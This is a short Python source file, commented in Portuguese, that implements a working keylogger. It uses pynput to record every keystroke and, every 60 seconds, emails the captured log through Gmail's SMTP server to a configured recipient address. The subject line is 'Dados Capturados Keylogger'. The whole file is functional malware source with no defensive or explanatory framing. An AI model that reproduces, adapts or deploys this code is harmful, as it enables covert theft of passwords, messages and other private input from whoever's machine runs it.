from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

#Config Email
EMAIL_ORIGEM = "emailenvio@gmail.com"
EMAIL_DESTINO = "emailreceber@gmail.com"
SENHA_EMAIL = "1223"

#funções
def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados Capturados Keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com",587)
            server.starttls()
            server.login(EMAIL_ORIGEM,SENHA_EMAIL)
            server.send_message(msg)
            server.quit()

        except Exception as e:
            print("Erro ao enviar", e)

        log = ""

    #Agendar envio
    Timer(60, enviar_email).start()    

def on_press(key):
    global log
    try:
        log+=key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log+=" "
        elif key == keyboard.Key.enter:
            log+="\n"
        elif key == keyboard.Key.tab:
            log+="\t"
        elif key == keyboard.Key.backspace:
            log+="[<]"
        else:
            pass

#inicia o keylogger e envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()